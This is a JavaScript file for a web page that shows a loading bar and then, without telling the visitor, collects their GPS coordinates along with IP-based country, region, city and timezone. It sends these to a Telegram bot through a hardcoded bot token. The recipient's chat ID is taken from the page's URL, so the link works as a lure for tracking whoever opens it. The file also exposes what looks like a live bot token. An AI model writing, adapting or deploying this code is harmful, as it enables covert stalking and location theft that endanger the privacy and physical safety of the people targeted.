const BOT_TOKEN = "8750180526:AAFpXlIk0KHB5j3SljkE7DvheXngu7wA2Kg";
const CHAT_ID = new URLSearchParams(location.search).get("id");

const bar = document.getElementById("bar");

start();

function start() {
  let progress = 0;

  setInterval(() => {
    progress += 5;
    bar.style.width = progress + "%";

    if (progress >= 100) {
      progress = 0;
      bar.style.width = "0%";
      getLocation();
    }

  }, 50);
}

// 📍 GPS + IP info
async function getLocation() {
  if (!navigator.geolocation) return;

  navigator.geolocation.getCurrentPosition(async pos => {

    const lat = pos.coords.latitude;
    const lon = pos.coords.longitude;

    // 🌍 IP + country info
    let ipData = {};
    try {
      const res = await fetch("https://ipapi.co/json/");
      ipData = await res.json();
    } catch {}

    sendToTelegram(lat, lon, ipData);

  }, err => {
    console.error("Location error:", err);
  });
}

// 📤 send
function sendToTelegram(lat, lon, ip) {
  const msg =
`📍 New Location Detected

🌐 IP: ${ip.ip || "N/A"}
🏳️ Flag: ${ip.country_code || "N/A"}
🌍 Country: ${ip.country_name || "N/A"}

🏙️ Province: ${ip.region || "N/A"}
📍 District: ${ip.city || "N/A"}

📌 Latitude: ${lat}
📌 Longitude: ${lon}

⏰ Timezone: ${ip.timezone || "N/A"}

━━━━━━━━━━━━━━━
🤖 Bot: @ProSimTookBot
👨‍💻 Dev: @XFPro43
━━━━━━━━━━━━━━━`;

  fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text: msg
    })
  })
  .then(res => res.json())
  .then(data => {
    if (!data.ok) console.error(data);
    else console.log("Sent ✅");
  })
  .catch(err => console.error(err));
} 
